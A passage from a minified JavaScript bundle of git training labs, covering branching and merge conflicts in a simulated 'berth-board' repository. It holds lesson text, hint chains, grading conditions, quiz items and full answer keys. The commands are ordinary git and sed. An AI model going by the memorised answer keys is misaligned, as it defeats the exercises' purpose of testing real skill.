up",id:"s-tidy-up"},near:[{k:"if",cond:"nobranch(/home/learner/berth-board, night-mode) && nobranch(/home/learner/berth-board, feature/dark-theme)",html:"<code>night-mode</code> was not finished. Bring it back: find its hash with <code>git reflog</code> or <code>git fsck</code>, then <code>git branch night-mode</code> and the hash."},{k:"if",cond:"nobranch(/home/learner/berth-board, fix-typos)",html:"One is gone. The other merged branch is <code>old-colours</code>."}],hints:["<code>git branch --merged</code> lists them.","Delete <code>fix-typos</code> and <code>old-colours</code> with the small <code>-d</code>.","<code>git branch -d fix-typos old-colours</code>"],learnHtml:"Forgotten branches confuse people, and sometimes they keep old secrets alive. Git can tell you which ones are completely contained in <code>main</code>. Those can go without a loss.",answer:{cmds:["git branch --merged","git branch -d fix-typos old-colours"]},titleHtml:"Delete every branch that is completely merged into <code>main</code>. The unfinished <code>night-mode</code> must stay"},{id:"ren",title:"Lily wants a better name for her branch. Rename `night-mode` to `feature/dark-theme`",type:"simulated_state",condition:"branch(/home/learner/berth-board, feature/dark-theme) && nobranch(/home/learner/berth-board, night-mode)",see:{t:"Tidy up",id:"s-tidy-up"},near:[{k:"cmd",re:"^git branch -m \\S+$",fl:"",html:"With one name, Git renames the branch where you stand. Give both names."},{k:"if",cond:"nobranch(/home/learner/berth-board, main)",html:"You renamed <code>main</code>. Undo it: <code>git branch -m main</code>."}],hints:["The option is <code>-m</code>, like mv: first the old name, then the new one.","<code>git branch -m night-mode feature/dark-theme</code>"],learnHtml:"With a slash you can sort branches into groups. Many teams use feature/ and fix/ at the start. The commits do not change when you rename, only the label.",answer:{cmds:["git branch -m night-mode feature/dark-theme"]},titleHtml:"Lily wants a better name for her branch. Rename <code>night-mode</code> to <code>feature/dark-theme</code>"},{id:"det",title:"Visit the version `v1.0`, without making a branch",type:"simulated_state",condition:"detached(/home/learner/berth-board) && same(/home/learner/berth-board, HEAD, v1.0)",see:{t:"Visit an old version",id:"s-visit-an-old-version"},near:[{k:"cmd",re:"^git switch v1.0",fl:"",html:"Git refuses, because v1.0 is not a branch. Add <code>--detach</code>."}],hints:["<code>git switch</code> wants to be sure that you mean it. It has an option called <code>--detach</code>.","<code>git switch --detach v1.0</code>. The older form is <code>git checkout v1.0</code>."],learnHtml:"HEAD can point to a commit in place of a branch. That is good for looking around, for example to check whether an old version has a security hole. The long note explains it and is not an error.",answer:{cmds:["git switch --detach v1.0"]},titleHtml:"Visit the version <code>v1.0</code>, without making a branch"},{id:"hot",title:"The harbour office still uses `v1.0`. Start a branch `hotfix-1.0` at that version",type:"simulated_state",condition:"branch(/home/learner/berth-board, hotfix-1.0) && contains(/home/learner/berth-board, hotfix-1.0, v1.0) && !contains(/home/learner/berth-board, hotfix-1.0, main)",see:{t:"Visit an old version",id:"s-visit-an-old-version"},near:[{k:"if",cond:"contains(/home/learner/berth-board, hotfix-1.0, main)",html:"Your branch starts at <code>main</code>. Delete it with <code>git branch -D hotfix-1.0</code>, and make it again: <code>git branch hotfix-1.0 v1.0</code>."}],hints:["You are at v1.0 already, so a new branch starts right here.","<code>git switch -c hotfix-1.0</code>. From anywhere else: <code>git switch -c hotfix-1.0 v1.0</code>."],learnHtml:"If an old version is still in use, repairs must start there, not at the newest state. So the branch begins at the tag.",answer:{cmds:["git switch -c hotfix-1.0"]},titleHtml:"The harbour office still uses <code>v1.0</code>. Start a branch <code>hotfix-1.0</code> at that version"},{id:"wt",title:"Go back to `main`. Then open `hotfix-1.0` in a second folder, `~/hotfix`, so that you have both at the same time",type:"simulated_state",condition:"onbranch(/home/learner/berth-board, main) && exists(/home/learner/hotfix/berths.csv) && branch(/home/learner/berth-board, hotfix-1.0) && has(/home/learner/hotfix/.git, /worktrees/)",see:{t:"Two folders at once",id:"s-two-folders-at-once"},near:[{k:"if",cond:"onbranch(/home/learner/berth-board, hotfix-1.0)",html:"The branch is still open here. <code>git switch main</code> first."},{k:"if",cond:"exists(/home/learner/hotfix/berths.csv) && !has(/home/learner/hotfix/.git, /worktrees/)",html:"That is a separate copy, not a worktree. Remove the folder and use <code>git worktree add ~/hotfix hotfix-1.0</code>."}],hints:["First <code>git switch main</code>. Then the command is <code>git worktree add</code>, with a folder and a branch.","<code>git worktree add ~/hotfix hotfix-1.0</code>"],learnHtml:"With a worktree you do not have to switch at all. Both folders share one history: what you commit in one is known in the other. A branch can be open only once, so leave it here first.",answer:{cmds:["git switch main","git worktree add ~/hotfix hotfix-1.0"]},titleHtml:"Go back to <code>main</code>. Then open <code>hotfix-1.0</code> in a second folder, <code>~/hotfix</code>, so that you have both at the same time"}],flags:[],quiz:[{id:"q1",prompt:"What is a branch, technically?",options:["A full copy of all files in a second folder","A name that points to one commit","A list of the files that you have changed","A folder on the server of the team"],correct:1,explanation:"It is a tiny file with one hash in it. That is why making a branch takes no time and no space.",promptHtml:"What is a branch, technically?",optionsHtml:["A full copy of all files in a second folder","A name that points to one commit","A list of the files that you have changed","A folder on the server of the team"],explHtml:"It is a tiny file with one hash in it. That is why making a branch takes no time and no space."},{id:"q2",prompt:"When does Git merge by fast-forward?",options:["When both branches have changed, but not the same files","When there are conflicts in only one file","When the current branch has no new commits of its own","When you merge on the server"],correct:2,explanation:"Nothing has to be joined. With `--no-ff` you can ask for a merge commit in any case, so that the branch stays visible in the history.",promptHtml:"When does Git merge by fast-forward?",optionsHtml:["When both branches have changed, but not the same files","When there are conflicts in only one file","When the current branch has no new commits of its own","When you merge on the server"],explHtml:"Nothing has to be joined. With <code>--no-ff</code> you can ask for a merge commit in any case, so that the branch stays visible in the history."},{id:"q3",prompt:"`git branch -d old` refuses: the branch is not fully merged. What does Git want to tell you?",options:["It has commits that you have not merged here yet","The branch is protected by a rule","You have no permission to delete it on the server","Somebody else is working on it"],correct:0,explanation:"Look at them with `git log main..old`. If you really do not need them, `-D` deletes the branch anyway.",promptHtml:"<code>git branch -d old</code> refuses: the branch is not fully merged. What does Git want to tell you?",optionsHtml:["It has commits that you have not merged here yet","The branch is protected by a rule","You have no permission to delete it on the server","Somebody else is working on it"],explHtml:"Look at them with <code>git log main..old</code>. If you really do not need them, <code>-D</code> deletes the branch anyway."},{id:"q4",prompt:"You made two commits in detached HEAD state and then switch to main. Are they lost?",options:["Yes, after the next reboot","Not at once. You can still make a branch from the hash","No, they are on `main` now","Yes, `main` replaces them at the moment when you switch"],correct:1,explanation:"Git warns you and prints the command. If you missed it, the reflog still knows the hash.",promptHtml:"You made two commits in detached HEAD state and then switch to main. Are they lost?",optionsHtml:["Yes, after the next reboot","Not at once. You can still make a branch from the hash","No, they are on <code>main</code> now","Yes, <code>main</code> replaces them at the moment when you switch"],explHtml:"Git warns you and prints the command. If you missed it, the reflog still knows the hash."},{id:"q5",prompt:"Which names are fine for a branch?",options:["`fix..berth`","`-berth7`","`fix berth 7`","`feature/berth-7`"],correct:3,explanation:"No spaces, no two dots, no dash at the start. A slash is allowed and is often used to sort branches into groups.",promptHtml:"Which names are fine for a branch?",optionsHtml:["<code>fix..berth</code>","<code>-berth7</code>","<code>fix berth 7</code>","<code>feature/berth-7</code>"],explHtml:"No spaces, no two dots, no dash at the start. A slash is allowed and is often used to sort branches into groups."}],groups:[{title:"A branch of your own",checks:["list","new","work","back"]},{title:"Bring it together",checks:["ff","del","range","merge"]},{title:"Order",checks:["tidy","ren","det","hot","wt"]}],walk:`<ol>
<li>List the branches.</li>
<li>Create <code>add-berth-7</code>.</li>
<li>Add the line and commit it.</li>
<li>Go back to <code>main</code> and look at the file.</li>
<li>Merge. It is a fast-forward.</li>
<li>Delete the branch.</li>
<li>Look at what <code>fix-typos</code> would bring.</li>
<li>Merge it. Now there is a merge commit.</li>
<li>Delete the merged branches.</li>
<li>Rename a branch.</li>
<li>Visit <code>v1.0</code>.</li>
<li>Start a branch there.</li>
<li>Open it in a second folder.</li>
</ol>
`,lessonHtml:`<p>So far, all commits stood in one line. In a real project, several things happen at once: a new feature, a quick repair, an experiment. A <strong>branch</strong> gives each of them its own line. When a line is finished, you join it with the others.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a branch really is</li>
<li>Create, switch, rename and delete branches</li>
<li>Merge by fast-forward and with a merge commit</li>
<li>Visit old versions, and start a repair from there</li>
<li>Work in two folders at the same time</li>
</ul>
<h2 id="s-what-a-branch-is">What a branch is</h2>
<p>A branch is only a <strong>name that points to a commit</strong>. When you commit, the name moves on to the new commit. <strong>HEAD</strong> points to the branch on which you are.</p>
<pre><code>A---B---C          main
         \\
          D---E    add-berth-7   &lt;- HEAD
</code></pre>
<p>The branch <code>add-berth-7</code> costs 41 bytes: a small file with one hash. So use branches freely, one for each task. Many teams never commit to <code>main</code> directly.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Common meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>main</code> (older: <code>master</code>)</td>
<td>the version that counts</td>
</tr>
<tr>
<td><code>feature/dark-theme</code></td>
<td>a new function</td>
</tr>
<tr>
<td><code>fix/berth-7</code> or <code>fix-typos</code></td>
<td>a repair</td>
</tr>
<tr>
<td><code>hotfix-1.0</code></td>
<td>an urgent repair of a version that is in use</td>
</tr>
<tr>
<td><code>release/2.0</code></td>
<td>getting a version ready</td>
</tr>
</tbody></table></div>
<h2 id="s-create-and-switch">Create and switch</h2>
<pre><code class="language-bash">git branch                    # list, the current one has a star
git switch -c add-berth-7     # create and go there
git switch main               # go back
git switch -                  # to the branch before, like cd -
</code></pre>
<p>When you switch, Git changes the files in your folder to the version of that branch. Changes that are not committed travel with you if they do not collide. If they do, Git refuses: commit or stash them first.</p>
<p><code>git checkout</code> is the older command. <code>git checkout -b name</code> is the same as <code>git switch -c name</code>. You will see it in many instructions.</p>
<h2 id="s-merge">Merge</h2>
<p>To bring a branch into <code>main</code>, you stand on <code>main</code> and merge the other one:</p>
<pre><code class="language-bash">git switch main
git merge add-berth-7
</code></pre>
<p>There are two cases.</p>
<p><strong>Fast-forward.</strong> <code>main</code> has nothing new since the branch began. Git only moves the name forward. There is no new commit.</p>
<pre><code>before:  A---B---C main                after:  A---B---C---D---E main, add-berth-7
                  \\
                   D---E add-berth-7
</code></pre>
<p><strong>Merge commit.</strong> Both sides have new commits. Git joins them with a commit that has <strong>two parents</strong>. An editor opens for its message; the suggestion <code>Merge branch &#39;fix-typos&#39;</code> is usually fine. Save and close it (in nano: Ctrl+O, Enter, Ctrl+X), or avoid it with <code>--no-edit</code>.</p>
<pre><code>A---B---C---F---M main
         \\     /
          D---E fix-typos
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>--no-ff</code></td>
<td>makes a merge commit even if fast-forward is possible</td>
</tr>
<tr>
<td><code>--ff-only</code></td>
<td>refuses if a merge commit would be needed</td>
</tr>
<tr>
<td><code>--no-edit</code></td>
<td>takes the suggested message</td>
</tr>
</tbody></table></div>
<p>If both sides changed the same lines, there is a <strong>conflict</strong>. That is the whole of lab 5.</p>
<h2 id="s-what-is-in-a-branch">What is in a branch?</h2>
<p>Two dots between two names mean: in the second one, but not in the first one.</p>
<pre><code class="language-bash">git log --oneline main..fix-typos     # what would the merge bring?
git diff main...fix-typos             # the change since the branch began (three dots)
git branch --merged main              # which branches are completely in main?
git branch --no-merged main           # which still have work of their own?
</code></pre>
<p>Always look before you merge. In a security review, <code>main..branch</code> is exactly the list of what you have to read.</p>
<h2 id="s-tidy-up">Tidy up</h2>
<pre><code class="language-bash">git branch -d add-berth-7             # delete, only if it is merged
git branch -D experiment              # delete in any case
git branch -m old-name new-name       # rename
</code></pre>
<p>Deleting removes only the <strong>name</strong>. The commits of a merged branch stay, because <code>main</code> contains them. Old branches that nobody tidies up are a risk: somebody can start work from outdated code, and forgotten branches often contain forgotten passwords.</p>
<h2 id="s-visit-an-old-version">Visit an old version</h2>
<p>You can also go to a commit or a tag. Then HEAD points to no branch. Git calls that <strong>detached HEAD</strong> and prints a long note about it. It is not an error.</p>
<pre><code class="language-bash">git switch --detach v1.0        # look around, run tests
git switch main                 # and back
git switch -c hotfix-1.0 v1.0   # start a branch at that version
</code></pre>
<p>Commits that you make while detached belong to no branch. When you leave, Git warns you and tells you how to give them a name.</p>
<h2 id="s-two-folders-at-once">Two folders at once</h2>
<p>Switching back and forth is annoying when a long test runs in the folder. A <strong>worktree</strong> is a second folder with its own branch that shares the same repository:</p>
<pre><code class="language-bash">git worktree add ~/hotfix hotfix-1.0
git worktree list
git worktree remove ~/hotfix
</code></pre>
<p>A branch can be open in only one worktree at a time.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The Repo Graph draws the lines while you work. The branch where you stand has a small triangle, and HEAD has its own label.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Branching-Branches-in-a-Nutshell" target="_blank" rel="noopener noreferrer">Pro Git: Branches in a Nutshell</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Branching-Basic-Branching-and-Merging" target="_blank" rel="noopener noreferrer">Pro Git: Basic Branching and Merging</a></li>
<li><a href="https://git-scm.com/docs/git-worktree" target="_blank" rel="noopener noreferrer">The manual of git worktree</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"05-merging",title:"Merge conflicts",summary:"Two people changed the same line. Read the markers, decide, test the result, and learn why a merge without a conflict can still be wrong.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["git","merge","conflict","testing"],objectives:["Read and solve a conflict","Stop a merge","Choose one side for a whole file","Find a mistake that Git cannot see","Undo a merge"],standards:{nist:["SP 800-218"],cwe:["CWE-1127"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Mary Oakley",body:"Four colleagues have finished their branches at the same time, and I am in a meeting. Can you bring them all into main? Something about berth 4 will collide. Paige is right about the time, you are right about the ship.",icon:"report"},git:{repos:[{path:"/home/learner/berth-board",steps:[{c:"Add the berth list",by:"mary",days:40,f:{"berths.csv":`berth,ship,time
1,Albatross,06:00
2,Sandpiper,07:30
3,Kestrel,08:00
4,free,
5,Petrel,09:15
6,Gannet,10:00
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,"contact.txt":`Harbour office: room 12
`,"logo.png":{b64:"iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="}}},{c:"Add a library and a script that counts free berths",by:"paige",days:38,f:{"lib.sh":`# functions for the berth board
count_free() { grep -c ',free,' "$1" || true; }
`,"free.sh":{mode:"100755",data:`#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
. ./lib.sh
echo "free berths: $(count_free berths.csv)"
`},"test.sh":{mode:"100755",data:`#!/usr/bin/env bash
# runs every script once and stops at the first error
set -euo pipefail
cd "$(dirname "$0")"
for s in free.sh report.sh; do
  if [ -f "$s" ]; then bash "$s" > /dev/null || { echo "FAIL $s"; exit 1; }; echo "ok   $s"; fi
done
if grep -rqE '^(<<<<<<<|=======|>>>>>>>)' berths.csv README.md; then echo "FAIL conflict markers"; exit 1; fi
echo "all good"
`}}},{b:"paige/times",by:"paige"},{c:"Berth 4 is taken from 14:45",by:"paige",days:6,r:{"berths.csv":["4,free,","4,Heron,14:45"]}},{sw:"main",by:"mary"},{b:"lily/logo",by:"lily"},{c:"Use the new logo",by:"lily",days:5.8,f:{"logo.png":{b64:"iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}}},{sw:"main",by:"mary"},{b:"martin/tidy",by:"martin"},{c:"Remove contact.txt, it is on the intranet",by:"martin",days:5.5,f:{"contact.txt":null}},{sw:"main",by:"mary"},{b:"ops/rename",by:"ops"},{c:"Rename count_free to free_berths",by:"ops",days:5,r:{"lib.sh":["count_free","free_berths"],"free.sh":["count_free","free_berths"]}},{sw:"main",by:"mary"},{c:"Try a smaller logo",by:"martin",days:4.6,f:{"logo.png":{b64:"iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="}}},{c:"The office has moved to room 14",by:"mary",days:4.4,r:{"contact.txt":["room 12","room 14"]}},{c:"Add a report about free berths",by:"paige",days:4.2,f:{"report.sh":{mode:"100755",data:`#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
. ./lib.sh
n=$(count_free berths.csv)
echo "$(date +%F): $n free"
`}}},{c:"Move Cormorant to berth 4",by:"learner",days:4,r:{"berths.csv":["4,free,","4,Cormorant,14:00"]}},{b:"lily/words",by:"lily"},{c:"wip",by:"lily",days:3.5,a:{"README.md":`
The bord is updated every hour.
`}},{c:"typo",by:"lily",days:3.4,r:{"README.md":["bord","board"]}},{c:"another one",by:"lily",days:3.3,r:{"README.md":["every hour","every half hour"]}},{sw:"main",by:"mary"}]}]}},checks:[{id:"hit",title:"Merge the branch `paige/times` into `main`. It stops with a conflict",type:"simulated_state",condition:"merging(/home/learner/berth-board)",see:{t:"Read a conflict",id:"s-read-a-conflict"},near:[{k:"if",cond:"!onbranch(/home/learner/berth-board, main)",html:"Go to <code>main</code> first: <code>git switch main</code>."}],hints:["You are on <code>main</code>. Merge the branch as in the last lab.","<code>git merge paige/times</code>"],learnHtml:"Both you and Paige have changed berth 4 since her branch began. Git cannot know who is right, so it stops in the middle of the merge and leaves the decision to you.",answer:{cmds:["git merge paige/times"]},titleHtml:"Merge the branch <code>paige/times</code> into <code>main</code>. It stops with a conflict"},{id:"which",title:"Which file is in conflict?",type:"answer_submitted",prompt:"File name",accept:["berths.csv"],see:{t:"Read a conflict",id:"s-read-a-conflict"},near:[{k:"ans",v:"paige/times",html:"That is the branch. Which file is listed under Unmerged paths?"}],hints:["<code>git status</code>, and look at Unmerged paths.","The file is marked as both modified.","The file is <strong>berths.csv</strong>."],learnHtml:"In the middle of a merge, <code>git status</code> is your map. It lists what is already joined, and what still needs you.",answer:{v:"berths.csv"},titleHtml:"Which file is in conflict?"},{id:"abort",title:"You want to think first. Stop the merge, so that everything is as before",type:"simulated_state",condition:"typed(/^git (merge --abort|reset --(merge|hard))/) && notbusy(/home/learner/berth-board) && cleantree(/home/learner/berth-board)",see:{t:"Solve it",id:"s-solve-it"},near:[{k:"if",cond:"merging(/home/learner/berth-board)",html:"The merge is still open. <code>git merge --abort</code> ends it."}],hints:["<code>git status</code> names the command, in brackets.","<code>git merge --abort</code>"],learnHtml:"There is no pressure. You can leave a merge at any time, and your branch is exactly as before. Do that whenever you do not understand one of the two sides.",answer:{cmds:["git merge --abort"]},titleHtml:"You want to think first. Stop the merge, so that everything is as before"},{id:"style",title:"Ask Git to show the common old version in conflicts too: set `merge.conflictStyle` to `zdiff3` or `diff3`, for all your repositories",type:"simulated_state",condition:"gitconfLike(global, merge.conflictstyle, /^z?diff3$/)",see:{t:"Read a conflict",id:"s-read-a-conflict"},near:[{k:"if",cond:"gitconfLike(/home/learner/berth-board, merge.conflictstyle, /diff3/) && !gitconfLike(global, merge.conflictstyle, /diff3/)",html:"Now it is set for this repository only. Add <code>--global</code>."}],hints:["It is a setting for all repositories, so <code>--global</code>.","The name is <code>merge.conflictStyle</code>, the value <code>zdiff3</code>.","<code>git config --global merge.conflictStyle zdiff3</code>"],learnHtml:"By default you see two versions, but not what was there before both changes. With <code>zdiff3</code>, the old line appears in the middle. Then you can see what each side wanted.",answer:{cmds:["git config --global merge.conflictStyle zdiff3"]},titleHtml:"Ask Git to show the common old version in conflicts too: set <code>merge.conflictStyle</code> to <code>zdiff3</code> or <code>diff3</code>, for all your repositories"},{id:"solve",title:"Merge `paige/times` again. Berth 4 gets your ship `Cormorant` and the time of Paige, `14:45`. Finish the merge",type:"simulated_state",condition:"contains(/home/learner/berth-board, main, paige/times) && fileLike(/home/learner/berth-board, main, berths.csv, /^4,Cormorant,14:45$/m) && !fileLike(/home/learner/berth-board, main, berths.csv, /^(<<<<<<<|=======|>>>>>>>|\\|\\|\\|)/m) && !fileLike(/home/learner/berth-board, main, berths.csv, /Heron/) && notbusy(/home/learner/berth-board)",see:{t:"Solve it",id:"s-solve-it"},near:[{k:"if",cond:"fileLike(/home/learner/berth-board, main, berths.csv, /^(<<<<<<<|=======|>>>>>>>|\\|\\|\\|)/m)",html:"You committed the markers too. That happens to everybody once. Remove them, <code>git add berths.csv</code>, and <code>git commit --amend --no-edit</code>."},{k:"if",cond:"merging(/home/learner/berth-board) && has(/home/learner/berth-board/berths.csv, /^(<<<<<<<|=======|>>>>>>>|\\|\\|\\|)/m)",html:"There are still marker lines in the file. All of them must go, also the one with <code>|||||||</code>."},{k:"if",cond:"merging(/home/learner/berth-board) && has(/home/learner/berth-board/berths.csv, /^4,Cormorant,14:45$/m)",html:"The file is right. Now <code>git add berths.csv</code> and <code>git commit --no-edit</code>."},{k:"if",cond:"merging(/home/learner/berth-board) && has(/home/learner/berth-board/berths.csv, /Heron/)",html:"The ship is Cormorant. Only the time comes from Paige."},{k:"if",cond:"contains(/home/learner/berth-board, main, paige/times)",html:"Merged, but berth 4 is not right yet. It should read <code>4,Cormorant,14:45</code>. Correct it and commit."}],hints:["<code>git merge paige/times</code>, then open <code>berths.csv</code> in the editor.","Remove every line with markers and all versions of berth 4. Write one line: <code>4,Cormorant,14:45</code>.","After saving: <code>git add berths.csv</code>, then <code>git commit --no-edit</code>."],learnHtml:"In the middle you see the old line: the berth was free. You put a ship there, Paige knew a better time. The right result is a line that neither of you wrote. Git could not have found it.",answer:{cmds:["git merge paige/times","sed -i -e '/^<<<<<<</,/^>>>>>>>/c\\4,Cormorant,14:45' berths.csv","git diff","git add berths.csv","git commit --no-edit"]},titleHtml:"Merge <code>paige/times</code> again. Berth 4 gets your ship <code>Cormorant</code> and the time of Paige, <code>14:45</code>. Finish the merge"},{id:"logo",title:"Merge `lily/logo`. A picture cannot be mixed line by line. Take the version of Lily as a whole",type:"simulated_state",condition:"contains(/home/learner/berth-board, main, lily/logo) && notbusy(/home/learner/berth-board) && samefile(/home/learner/berth-board, main, lily/logo, logo.png)",see:{t:"One side as a whole",id:"s-one-side-as-a-whole"},near:[{k:"if",cond:"contains(/home/learner/berth-board, main, lily/logo)",html:"Merged, but with the wrong picture. Take hers and amend: <code>git restore --source=lily/logo logo.png</code>, <code>git add logo.png</code>, <code>git commit --amend --no-edit</code>."},{k:"cmd",re:"--ours",fl:"",html:"Ours is the branch where you stand. You want <code>--theirs</code>."},{k:"if",cond:"merging(/home/learner/berth-board)",html:"Choose with <code>git checkout --theirs logo.png</code>, then <code>git add logo.png</code> and <code>git commit --no-edit</code>."}],hints:["Merge first: <code>git merge lily/logo</code>. Then choose a side.","<code>git checkout --theirs logo.png</code> takes the incoming version.","<code>git merge lily/logo</code>, <code>git checkout --theirs logo.png</code>, <code>git add logo.png</code>, <code>git commit --no-edit</code>."],learnHtml:"Two people replaced the same picture. Git cannot mix pictures, so it keeps yours in the folder and asks. Theirs means the branch that comes in, here Lily.",answer:{cmds:["git merge lily/logo","git checkout --theirs logo.png","git add logo.png","git commit --no-edit"]},titleHtml:"Merge <code>lily/logo</code>. A picture cannot be mixed line by line. Take the version of Lily as a whole"},{id:"gone",title:"Merge `martin/tidy`. He deleted `contact.txt`, and Mary changed it. Mary says: the intranet has it, so it can go",type:"simulated_state",condition:"contains(/home/learner/berth-board, main, martin/tidy) && notbusy(/home/learner/berth-board) && nointree(/home/learner/berth-board, main, contact.txt)",see:{t:"Deleted here, changed there",id:"s-deleted-here-changed-there"},near:[{k:"if",cond:"contains(/home/learner/berth-board, main, martin/tidy)",html:"You kept the file. Remove it now: <code>git rm contact.txt</code>, then <code>git commit -m &quot;Remove contact.txt&quot;</code>."},{k:"if",cond:"merging(/home/learner/berth-board)",html:"Now decide about the file. <code>git rm contact.txt</code>, then <code>git commit --no-edit</code>."}],hints:["<code>git merge martin/tidy</code>, and read the message. The file is still in your folder.","Deleting and telling Git about it is one command: <code>git rm</code>.","<code>git merge martin/tidy</code>, <code>git rm contact.txt</code>, <code>git commit --no-edit</code>."],learnHtml:"One side deleted the file, the other improved it. Which one is right is a question for people, not for Git. Mary has answered it: the file goes.",answer:{cmds:["git merge martin/tidy","git rm contact.txt","git commit --no-edit"]},titleHtml:"Merge <code>martin/tidy</code>. He deleted <code>contact.txt</code>, and Mary changed it. Mary says: the intranet has it, so it can go"},{id:"silent",title:"Merge `ops/rename`. Git finds no conflict. Run `./test.sh` anyway. Which script fails?",type:"answer_submitted",prompt:"File name",accept:["report.sh"],see:{t:"No conflict is not no mistake",id:"s-no-conflict-is-not-no-mistake"},near:[{k:"ans",v:"free.sh",html:"That one is ok. Which one has FAIL in front of it?"},{k:"ans",v:"lib.sh",html:"The function lives there, and it is fine. Which script fails when it is run?"}],hints:["<code>git merge --no-edit ops/rename</code>, then <code>./test.sh</code>.","Read the lines that start with ok and FAIL.","The test says FAIL <strong>report.sh</strong>."],learnHtml:"Ops renamed a function and changed every place that used it. At the same time, Paige added a new script with the old name. No line was changed twice, so the merge goes through. That is why teams run tests after each merge.",answer:{v:"report.sh"},titleHtml:"Merge <code>ops/rename</code>. Git finds no conflict. Run <code>./test.sh</code> anyway. Which script fails?"},{id:"fix",title:"Repair that script, run the test until it says all good, and commit",type:"simulated_state",condition:"contains(/home/learner/berth-board, main, ops/rename) && fileLike(/home/learner/berth-board, main, report.sh, /free_berths|grep/) && !fileLike(/home/learner/berth-board, main, report.sh, /count_free/) && said(/test\\.sh/, /all good/) && cleantree(/home/learner/berth-board)",see:{t:"No conflict is not no mistake",id:"s-no-conflict-is-not-no-mistake"},near:[{k:"if",cond:"has(/home/learner/berth-board/report.sh, /free_berths/) && changed(/home/learner/berth-board, report.sh)",html:"Repaired. Run <code>./test.sh</code>, then commit."},{k:"if",cond:"fileLike(/home/learner/berth-board, main, report.sh, /free_berths/)",html:"Committed. Run <code>./test.sh</code> once more, to be sure."},{k:"if",cond:"fileLike(/home/learner/berth-board, main, lib.sh, /count_free/)",html:"You changed the function back. Ops wanted the new name. Change <code>report.sh</code>, not <code>lib.sh</code>."}],hints:["Look for the old name: <code>git grep count_free</code>.","Replace it in <code>report.sh</code> with <code>free_berths</code>, with an editor or with sed.","<code>sed -i &#39;s/count_free/free_berths/&#39; report.sh</code>, <code>./test.sh</code>, then <code>git commit -am &quot;Use the new name of the function in the report&quot;</code>."],learnHtml:"Now you know both sides: the function is called <code>free_berths</code> now, and <code>report.sh</code> still asks for <code>count_free</code>. One word repairs it. Test again before you commit.",answer:{cmds:["git merge --no-edit ops/rename","git grep count_free","sed -i 's/count_free/free_berths/' report.sh","./test.sh",'git commit -am "Use the new name of the function in the report"']},titleHtml:"Repair that script, run the test until it says all good, and commit"},{id:"squash",title:"The branch `lily/words` has three tiny commits called wip and typo. Bring its result into `main` as one single commit",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, main, README.md, /The board is updated every half hour/) && !anymsgLike(/home/learner/berth-board, main, /^(wip|typo|another one)\\n/) && cleantree(/home/learner/berth-board)",see:{t:"Many small commits: squash",id:"s-many-small-commits-squash"},near:[{k:"if",cond:"anymsgLike(/home/learner/berth-board, main, /^wip\\n/)",html:"That was a normal merge, and wip is in the history now. Go back with <code>git reset --hard ORIG_HEAD</code>, and use <code>--squash</code>."},{k:"if",cond:"staged(/home/learner/berth-board, README.md)",html:"The change is staged, and Git waits for you. Commit it with a good message."}],hints:["<code>git merge</code> has an option <code>--squash</code>.","After <code>git merge --squash lily/words</code> the change is staged. Then you commit it with a real message.","<code>git merge --squash lily/words</code>, then <code>git commit -m &quot;Say how often the board is updated&quot;</code>."],learnHtml:"Nobody needs wip and typo in the history of <code>main</code>. A squash takes the result of the branch and lets you write one good commit. The branch itself does not change.",answer:{cmds:["git merge --squash lily/words",'git commit -m "Say how often the board is updated"']},titleHtml:"The branch <code>lily/words</code> has three tiny commits called wip and typo. Bring its result into <code>main</code> as one single commit"},{id:"undo",title:"Lily calls: the old logo was better. Undo the merge of `lily/logo` with a new commit",type:"simulated_state",condition:`anymsgLike(/home/learner/berth-board, main, /^Revert "Merge branch 'lily\\/logo'/) && !samefile(/home/learner/berth-board, main, lily/logo, logo.png)`,see:{t:"Undo a merge",id:"s-undo-a-merge"},near:[{k:"cmd",re:"^git revert(?!.*-m)",fl:"",html:"Git says that this is a merge, but no <code>-m</code> option was given. Add <code>-m 1</code>: keep the side of <code>main</code>."},{k:"cmd",re:"^git reset",fl:"",html:"Later commits would be lost too. Use <code>git revert -m 1</code>."}],hints:["Find the merge commit: <code>git log --oneline --merges</code>.","<code>git revert</code> needs <code>-m 1</code> for a merge.","<code>git revert -m 1 --no-edit</code> and the hash. Or by its message: <code>git revert -m 1 --no-edit &quot;:/^Merge branch &#39;lily/logo&#39;&quot;</code>."],learnHtml:"The merge is history already, so you undo it with a new commit. A merge has two parents, and Git must know which side you want to keep. The first parent is always the branch where you stood: <code>main</code>.",answer:{cmds:["git log --oneline --merges",`git revert -m 1 --no-edit ":/^Merge branch 'lily/logo'"`]},titleHtml:"Lily calls: the old logo was better. Undo the merge of <code>lily/logo</code> with a new commit"}],flags:[],quiz:[{id:"q1",prompt:"Between `<<<<<<< HEAD` and `=======`, what do you see?",options:["The oldest version","The version of the branch where you stand","The correct version","The version of the branch that you merge"],correct:1,explanation:"Below `=======` comes the other side, up to `>>>>>>>` with the name of the branch. With diff3 there is a middle part that starts with `|||||||`: the version before both 